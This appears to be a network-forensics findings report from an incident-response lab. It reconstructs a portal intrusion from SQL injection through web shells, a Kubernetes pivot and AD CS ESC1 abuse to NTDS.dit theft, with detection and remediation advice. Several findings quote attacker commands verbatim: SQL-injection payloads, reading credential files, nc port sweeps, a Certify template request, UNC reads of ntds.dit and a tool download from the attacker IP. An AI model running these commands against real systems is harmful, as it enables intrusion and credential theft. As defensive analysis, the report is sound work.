# Findings — Network Forensics

All times UTC. Severity ≠ confidence. Findings use the required format. Credential/secret
**values are never reproduced**; only their use and location. Artifacts referenced as
`EVID-NF-##` in `supporting/`.

Classification legend: **directly-observed** (seen in evidence), **corroborated** (matches
≥1 independent source), **inference** (analytical deduction), **unconfirmed**, **contradicted**.

---

## NF-01 — Internet-facing SQL injection against the MizanPay portal (`web01`)

- **Summary:** The attacker (`37.27.52.19`) reached the MizanPay portal through the Application
  Gateway and, within ~2 minutes of first contact, began blind/UNION SQL injection on the
  `ref` parameter of `/Track.aspx` (and the parallel `/api/track`).
- **Severity:** Critical
- **Confidence:** High (directly-observed)
- **Affected Assets:** web01 (10.10.1.20), MizanPay portal; PostgreSQL behind it
- **Evidence:** `web01/http.log` — 48,402 attacker-identified requests 18:54:14Z–23:41:21Z
  (`EVID-NF-01`). First request `GET /` 18:54:14Z; `GET /robots.txt` 18:55:50Z; `GET /admin/`
  18:56:07Z; first injection `GET /Track.aspx?ref=' UNION SELECT version()::text,…--` 18:56:12Z.
- **Analysis:** The parameter is injectable in both the legacy page and the API route. The
  attacker iterated UNION column-count discovery, `current_user`/`version()`, `pg_read_file()`
  and `information_schema` enumeration — classic PostgreSQL SQLi tradecraft.
- **Corroboration:** Matches prior investigation (SQLi `/Track.aspx?ref=` initial access).
  Suricata fired `ET HUNTING curl User-Agent to Dotted Quad` from 19:11Z.
- **Alternative Explanations:** A legitimate load test could produce similar volume, but not
  union-select/`pg_read_file` payloads.
- **Assessment:** Confirmed initial access vector.
- **MITRE ATT&CK:** T1190 (Exploit Public-Facing Application); T1071.001.
- **Recommendations:** Parameterise queries; WAF rule on `UNION SELECT`/`COPY … FROM PROGRAM`
  in `ref`; alert on `pg_read_file`.
- **References:** `EVID-NF-01`, `supporting/webshell_and_sqli_commands_redacted.txt`.

---

## NF-02 — Unrestricted file upload delivered ASPX/ASHX web shells to the portal

- **Summary:** Using the portal's KYC upload feature (`POST /kyc/Upload.aspx`) the attacker
  wrote `.ASHX` web shells (and probed many other executable extensions) into the
  `uploads/kyc/` tree, which were then hit hundreds of times.
- **Severity:** Critical
- **Confidence:** High (directly-observed)
- **Affected Assets:** web01
- **Evidence:** `EVID-NF-01`; `EVID-NF-02`. Webshell files touched: `f.ASHX` (504),
  `g.ASHX` (148), `sh.ASHX` (144), `s.ASHX` (34), `put.ASHX` (30), `e.ASHX` (13), `r.ASHX` (4),
  `srv.ASHX`, `y.ASHX`. Upload/extension-probing attempts: `t.xml`, `mz.soap`, `t.soap`,
  `t.asa`, `t.asax`, `t.ascx`, `t.cs`, `t.vb`, `t.master`, `t.svc`, `t.xamlx`, `exec.aspx.jpg`,
  `bad.soap`, `t.rem`, `web.config`.
- **Analysis:** First shell upload at 18:56:33Z. `f.ASHX` (`p=` = file read), `sh.ASHX`
  (`c=` = command), `put.ASHX` (`p=` = file write), `s.ASHX` (`c=`) are distinct capability
  shells. The extension probing indicates the attacker searching for an executable handler.
- **Corroboration:** Matches prior `f.ASHX` web shell finding and IIS logs.
- **Alternative Explanations:** none credible.
- **Assessment:** Confirmed web-shell persistence; the web shells are the primary C2 channel
  into the Windows estate.
- **MITRE ATT&CK:** T1505.003 (Web Shell); T1190.
- **Recommendations:** Restrict upload by extension + content; disable ASHX/ASMX in the upload
  directory; monitor new files under web-root upload folders.
- **References:** `EVID-NF-01`, `EVID-NF-02`.

---

## NF-03 — SQL injection pivoted to PostgreSQL `COPY … FROM PROGRAM` command execution on `lnx01`

- **Summary:** The attacker escalated the SQLi to OS command execution on the database host
  `lnx01` via `COPY … FROM PROGRAM 'sh -c "…"'`, capturing command output through a staging
  table (`artex_out*`, `i144_out`, `artx_out*`) read back over the same `ref` parameter.
- **Severity:** Critical
- **Confidence:** High (directly-observed)
- **Affected Assets:** lnx01 (10.10.1.30); PostgreSQL running as `postgres`
- **Evidence:** `EVID-NF-03` — commands visible verbatim on the wire 19:13Z–23:38Z, e.g.
  service/unitfile enumeration, `cat /etc/systemd/system/mizanpay-api.service`,
  `cat /opt/mizanpay/.env`, `kubectl --kubeconfig /opt/mizan-deploy/kubeconfig get secrets -n kube-system`.
- **Analysis:** Confirms the prior chain (Postgres `COPY … FROM PROGRAM` → recon → kubeconfig
  read). Wire shows the DB service account has OS command rights and world-readable kubeconfig.
- **Corroboration:** Matches prior findings (lnx01 DB staging, `/opt/mizan-deploy/kubeconfig`).
- **Alternative Explanations:** none credible.
- **Assessment:** Confirmed pivot from web to Linux DB host.
- **MITRE ATT&CK:** T1059.004 (Unix Shell); T1190; T1610.
- **Recommendations:** Revoke `pg_execute_server_program`; least-privilege DB role; fix
  kubeconfig permissions (0644 → 0600/root).
- **References:** `EVID-NF-03`, `EVID-NF-05`.

---

## NF-04 — Internal reconnaissance: LNX01 port-scanned the Kubernetes subnet (kubelet 10250)

- **Summary:** From `lnx01` the attacker ran targeted port sweeps of `10.10.3.0/24` and
  `10.10.3.10/.11` across ports `10250 8443 8080 8001 80 443 22` and a 30000–30600 range.
- **Severity:** High
- **Confidence:** High (directly-observed)
- **Affected Assets:** k8s01 (10.10.3.10), k8s02 (10.10.3.11), subnet 10.10.3.0/24
- **Evidence:** `EVID-NF-03` (`for p in 10250 8443 …; seq 1 254 | xargs … nc -z …10.10.3.@ $p`;
  `seq 30000 30600 | xargs … nc -z … 10.10.3.11 @`). `lnx01/conn.log` S0 (unanswered SYN) bursts
  to `37.27.52.19` on 8899/8080/8787/8788/3128/8118/8800 (see NF-13).
- **Analysis:** Direct discovery of the kubelet API (10250) that the attacker then abused (NF-10).
- **Corroboration:** Matches prior kubelet 10250 pivot.
- **Alternative Explanations:** none.
- **Assessment:** Confirmed discovery/lateral movement.
- **MITRE ATT&CK:** T1046; T1613.
- **Recommendations:** NetworkPolicy deny pod→10250 except control plane; disable anonymous
  kubelet auth.
- **References:** `EVID-NF-03`.

---

## NF-05 — Credentialed LDAP/AD enumeration using `svc_settle`

- **Summary:** On `lnx01` the attacker ran a custom LDAP client (`/tmp/ld.py`) against
  `10.10.1.10:636` authenticating as `MIZAN\svc_settle`, enumerating computers, privileged
  accounts and trusts.
- **Severity:** High
- **Confidence:** High (directly-observed, credential use)
- **Affected Assets:** dc01 (10.10.1.10); account `svc_settle`
- **Evidence:** `EVID-NF-03` — `python3 /tmp/ld.py 10.10.1.10:636 'DC=corp,DC=mizanchain,DC=com'
  '(objectClass=computer)' … 2 'MIZAN\svc_settle' '<redacted>'`; filters for
  `userAccountControl:…:=4194304` (DONT_EXPIRE_PASSWORD) and `trustedDomain`.
- **Analysis:** The `-S` style base-recon of AD from Linux; sets up the later ADCS abuse.
- **Corroboration:** Matches prior `svc_settle` / mediation-account findings.
- **Alternative Explanations:** none.
- **Assessment:** Confirmed domain enumeration.
- **MITRE ATT&CK:** T1087.002; T1018; T1482.
- **Recommendations:** Rotate `svc_settle`; alert on LDAPS queries from `lnx01`; disable
  DONT_EXPIRE_PASSWORD on service accounts.
- **References:** `EVID-NF-03`.

---

## NF-06 — Tooling and second-stage downloads from the C2 (`artex.agenticir.si`)

- **Summary:** `lnx01` fetched `/lib.tgz` from `http://37.27.52.19` (308) and the Windows estate
  retrieved `mk.exe` (1,355,264 B) and `Certify.exe` (995,840 B) through the `f.ASHX`/
  `put.ASHX` shells.
- **Severity:** High
- **Confidence:** High (directly-observed)
- **Affected Assets:** lnx01, web01
- **Evidence:** `EVID-NF-01` (`GET http://37.27.52.19/lib.tgz` 20:28:10Z, 20:29:19Z, 20:29:23Z),
  `EVID-NF-04` (`mk.exe` ×3 at 1,355,264 B; `Certify.exe` 995,840 B), Suricata
  `ET INFO Dotted Quad Host TGZ Request` ×7 (20:28–20:29Z), `ET HUNTING curl User-Agent to
  Dotted Quad` ×39 (from 19:11Z).
- **Analysis:** The dotted-quad TGZ retrieval and curl-to-IP alerting uniquely fingerprint the
  tooling channel.
- **Corroboration:** `mk.exe` sha256 recorded in prior investigation.
- **Alternative Explanations:** none.
- **Assessment:** Confirmed tool delivery from attacker infrastructure.
- **MITRE ATT&CK:** T1105 (Ingress Tool Transfer); T1071.001.
- **Recommendations:** Egress-deny raw IPs; alert on curl-to-dotted-quad and TGZ-over-HTTP from
  servers; hash-block `mk.exe`.
- **References:** `EVID-NF-01`, `EVID-NF-04`.

---

## NF-07 — AD CS ESC1 abuse visible on the wire (Certify → `MizanVPNUser` for `adm.r.cruz`)

- **Summary:** The attacker used `Certify.exe` from the web shell to identify a vulnerable
  template and request a certificate `--template MizanVPNUser --upn adm.r.cruz@corp.mizanchain.com`
  from `ca01` (`MizanChain-Root-CA`), targeting domain-admin `adm.r.cruz`.
- **Severity:** Critical
- **Confidence:** High (directly-observed)
- **Affected Assets:** web01 (executing host), ca01 (10.10.1.25), dc01, account `adm.r.cruz`
- **Evidence:** `EVID-NF-02` / `supporting/webshell_and_sqli_commands_redacted.txt` —
  `Certify.exe enum-templates --filter-vulnerable --filter-enabled`, then
  `Certify.exe request --ca ca01.corp.mizanchain.com\MizanChain-Root-CA --template MizanVPNUser
  --upn adm.r.cruz@corp.mizanchain.com` at 20:31:30–20:32:36Z.
- **Analysis:** Shows the certificate-template discovery and the ESC1 request, exactly the
  prerequisites for PKINIT → DCSync that follow. Wire alone cannot show the CA issuance result,
  but the CA-side issuance is corroborated in the prior ADCS findings.
- **Corroboration:** Matches prior ESC1 `MizanVPNUser` / `adm.r.cruz` chain.
- **Alternative Explanations:** none.
- **Assessment:** Confirmed AD CS abuse.
- **MITRE ATT&CK:** T1649; T1556.006; T1078.002.
- **Recommendations:** Fix ESC1 (remove enrollee-supplied subject / enforce manager approval);
  audit `4886/4887` for `MizanVPNUser`.
- **References:** `EVID-NF-02`, `EVID-NF-06`.

---

## NF-08 — `NTDS.dit` and `SYSTEM` exfiltration over the web shell from the domain controller

- **Summary:** The `f.ASHX` file-read shell pulled `ntds.dit` and `SYSTEM` from dc01 over a UNC
  path, returning them through the portal over HTTP.
- **Severity:** Critical
- **Confidence:** High (directly-observed)
- **Affected Assets:** dc01 (10.10.1.10) → web01 → App Gateway (`10.10.4.4`) → attacker
- **Evidence:** `web01/http.log`
  - 20:34:00Z `GET /uploads/kyc/CUS-777777/f.ASHX?p=\\10.10.1.10\artx\SYSTEM` → `resp=19,472,384`
  - 20:34:04Z `GET …f.ASHX?p=\\10.10.1.10\artx\ifm\Active Directory\ntds.dit` → `resp=100,663,296`
  - `web01/conn.log` `10.10.1.20:59262 → 10.10.1.10:445` (SMB, `resp=48,286,358`) 20:33:57Z
  - `web01/conn.log` `10.10.4.4 → 10.10.1.20:80` (`resp=120,222,595`) 20:33:57Z
- **Analysis:** dc01's `C$`/share was accessible to the web-shell identity; the DC hive pair was
  staged and streamed out. The 100,663,296 B payload is the NTDS.dit (prior file value
  100,663,523 B reflects on-disk vs captured length).
- **Corroboration:** Matches prior exfil finding (`f.ASHX` 20:34:04, NTDS.dit 100,663,523 B).
- **Alternative Explanations:** none.
- **Assessment:** Confirmed domain credential material theft.
- **MITRE ATT&CK:** T1003.003 (NTDS); T1041 (Exfil over C2).
- **Recommendations:** No service account with share access to DC admin$; monitor SMB reads of
  `ntds.dit`; block outbound GET of 90 MB+ via upload dirs.
- **References:** `EVID-NF-07` (`supporting/web01_exfil_timeline.txt`).

---

## NF-09 — Fleet-wide workstation data exfiltration via the file-read shell

- **Summary:** After the DC, the `f.ASHX` shell pulled user/OS artifacts (NTUSER hives, browser,
  OneDrive, RDP cache) for ws01–ws07 and staged `kyc.zip`/treasury files.
- **Severity:** High
- **Confidence:** High (directly-observed)
- **Affected Assets:** ws01–ws07, web01
- **Evidence:** `EVID-NF-07` — e.g. `i237_ws01__NTUSER.hiv` (2,142,413), `i237_ws04__NTUSER.hiv`
  (2,097,357), `…__Terminal_Server_Client__Cache__Cache0000.bin` (2,016,986), `C:\Temp\artex_stage\kyc.zip`
  (28,668), `C:\Temp\treasury\Settlements\SETTLE-*.csv/.sig`, `Treasury_Committee_Minutes_Nov2026.docx`.
  Total `f.ASHX` response bytes = **148,482,215 (141.6 MiB)**.
- **Analysis:** Systematic per-host collection staged as `i230_/i237_<host>__<path>`.
- **Corroboration:** Matches prior exfil volume estimate (~179 MiB incl. command output).
- **Alternative Explanations:** none.
- **Assessment:** Confirmed mass collection + exfil.
- **MITRE ATT&CK:** T1005; T1119; T1041.
- **Recommendations:** UEBA on bulk reads via web upload dirs; restrict share ACLs.
- **References:** `EVID-NF-07`.

---

## NF-10 — Kubelet API abuse: lnx01 pulled large volumes from k8s node `10250`

- **Summary:** `lnx01` (10.10.1.30) → `k8s02` (10.10.3.11) `:10250` TLS flows returned very
  large responses, consistent with kubelet `/run`/exec or log endpoints being abused.
- **Severity:** High
- **Confidence:** Medium-High (directly-observed flows; endpoint identity inferred)
- **Affected Assets:** k8s01/k8s02 (10.10.3.10/.11), lnx01
- **Evidence:** `lnx01b`/`k8s02b` `conn.log`: `10.10.1.30 → 10.10.3.11:10250` `resp=111,179,371` (23:01:17Z),
  `resp=110,588,190` (22:55:31Z), `resp=36,069,931` (22:59:46Z).
- **Analysis:** Anonymous/weak kubelet on 10250 allowed large reads; aligns with prior
  `10250 /run` finding.
- **Corroboration:** Prior kubelet 10250 abuse; NF-04 discovery.
- **Alternative Explanations:** Legit monitoring could hit 10250, but not 100 MB+ pulls from the
  DB host minutes after the SQLi.
- **Assessment:** Confirmed; endpoint sub-path inferred.
- **MITRE ATT&CK:** T1613; T1610.
- **Recommendations:** Disable anonymous kubelet; restrict 10250 to control plane.
- **References:** `EVID-NF-03`.

---

## NF-11 — Suricata independently detected the intrusion

- **Summary:** The shipped Suricata set raised ranked hunting alerts that align with the chain;
  the pre-run baseline raised only stream-decode noise.
- **Severity:** Medium (detection efficacy evidence)
- **Confidence:** High (directly-observed)
- **Affected Assets:** fleet
- **Evidence:** `EVID-NF-08` (`supporting/suricata_signature_counts.txt`). Ranked sigs:
  `ET HUNTING curl User-Agent to Dotted Quad` ×39; `ET HUNTING ZIP file exfiltration over raw TCP`
  ×23; `ET HUNTING Single NULL Byte Port 443` ×27; `ET INFO Dotted Quad Host TGZ Request` ×7;
  `ET USER_AGENTS WinRM User Agent - Possible Lateral Movement` ×6;
  `ET INFO SMB2 NT Create AndX … DLL … Possible Lateral Movement` ×8;
  `ET HUNTING Python-urllib/ Suspicious User Agent` ×27; `GPL ATTACK_RESPONSE id check returned root` ×48.
- **Analysis:** Signature timing (curl-to-IP from 19:11Z; TGZ 20:28Z) tracks the wire timeline.
- **Alternative Explanations:** None; baseline is quiet (3 stream alerts).
- **Assessment:** Confirmed detections; see `detection_opportunities.md`.
- **MITRE ATT&CK:** mapping in `detection_opportunities.md`.
- **References:** `EVID-NF-08`.

---

## NF-12 — Attacker infrastructure resolution

- **Summary:** `37.27.52.19` = `artex.agenticir.si`; a Tailscale FQDN
  `artex.tail8bbedf.ts.net` also appears, indicating a Tailscale-linked attack host.
- **Severity:** Informational
- **Confidence:** High (directly-observed DNS)
- **Evidence:** `EVID-NF-09`; `*/dns.log`: `artex.agenticir.si A ["37.27.52.19"]`;
  `artex.tail8bbedf.ts.net` (NODATA); ssl SNI `artex.agenticir.si` ×67 to 37.27.52.19.
- **Assessment:** Attacker host both a public VPS and a Tailscale node.
- **MITRE ATT&CK:** T1583.003.
- **References:** `EVID-NF-09`.

---

## NF-13 — Egress host repeatedly probed `37.27.52.19` on odd ports (C2/tunnel probing)

- **Summary:** `lnx01` and `web01` sent unanswered SYNs (S0) to `37.27.52.19` on
  8899/8080/8787/8788/3128/8118/8800, in slow repeated bursts.
- **Severity:** Medium
- **Confidence:** Medium (flows directly-observed; purpose inferred)
- **Affected Assets:** lnx01, web01
- **Evidence:** `EVID-NF-10` (`lnx01/conn.log`, `web01/conn.log`). Bursts 19:52Z–20:28Z;
  `8800` retried many times with `S0`.
- **Analysis:** Pattern consistent with a tool probing for an open C2/proxy listener
  (3128=squid, 8118=privoxy) or a chisel/sshuttle-style tunnel setup; no TCP handshake completed
  (all `S0`), so no session established.
- **Alternative Explanations:** A scanner looking for the attacker's own infrastructure; or
  leftover tooling attempting reverse shells to closed ports.
- **Assessment:** Likely attack tooling; outcome (tunnel) unconfirmed.
- **MITRE ATT&CK:** T1090; T1571.
- **References:** `EVID-NF-10`.

---

## NF-14 — `57.150.59.97` is Azure Blob (lab storage), not attacker exfil (contradiction guard)

- **Summary:** Multi-hundred-MB/GiB outbound TLS uploads to `57.150.59.97` at 20:28Z–23:48Z are
  to Azure Blob (`stmizanbackups`, `stpcap…`), i.e. the lab's backup and packet-capture storage,
  not attacker exfiltration.
- **Severity:** Informational (anti-misattribution)
- **Confidence:** High (directly-observed)
- **Evidence:** `EVID-NF-09` — SNIs to 57.150.59.97: `stmizanbackups.blob.core.windows.net`,
  `stpcap8dd530e7.blob.core.windows.net`; DNS `…blob.core.windows.net → …store.core.windows.net, 57.150.59.97`.
  Uploads: lnx01 1.0 GiB 20:28:40Z; k8s02 1.0 GiB 20:31:17Z; fs01/dc01/ca01/web01/ws* 60–330 MB at 23:48Z (capture stop).
- **Analysis:** The 23:48Z burst coincides with capture rollover/stop on the 13 hosts and mirrors
  the pcap-upload design described in the dataset README. Volume and targets are consistent with
  backups + capture shipping, not the attack.
- **Assessment:** Excluded from the attack chain to avoid over-claiming. Genuine exfil is NF-08/NF-09.
- **References:** `EVID-NF-09`.

---

## NF-15 — Repeated portal login attempts (brute force / credential stuffing)

- **Summary:** `POST /api/login` returned 401 on 21,169 of 21,170 calls, and `/admin/Default.aspx`
  returned 200 on 21,167 calls — high-rate credential testing against the portal.
- **Severity:** Medium
- **Confidence:** High (directly-observed)
- **Evidence:** `EVID-NF-01`.
- **Analysis:** Sustained 401s = failed auth attempts; paired with the shells, consistent with
  using the portal both as injection target and credential target.
- **Corroboration:** Prior portal auth-log findings.
- **Assessment:** Confirmed password-guessing / automated auth attempts.
- **MITRE ATT&CK:** T1110.001.
- **Recommendations:** Rate-limit/`lockout` + alert on 401 spikes.
- **References:** `EVID-NF-01`.

---

## NF-16 — Capture gaps (rollover breaks)

- **Summary:** Documented capture breaks exist where sessions rolled over.
- **Severity:** Low (evidence limitation)
- **Confidence:** High
- **Evidence:** `capinfos.tsv` gaps: egress01 20:22:10→20:27:42 and 21:13:07→21:17:05; lnx01
  20:28:36→20:34:08; k8s02 20:31:15→20:34:11. End of run: 13 hosts stop 23:48Z; lnx01 00:41Z, k8s02 01:34Z.
- **Assessment:** Some 3–6-minute windows are missing (README corroborates). See `limitations.md`.
- **References:** `capinfos.tsv`.
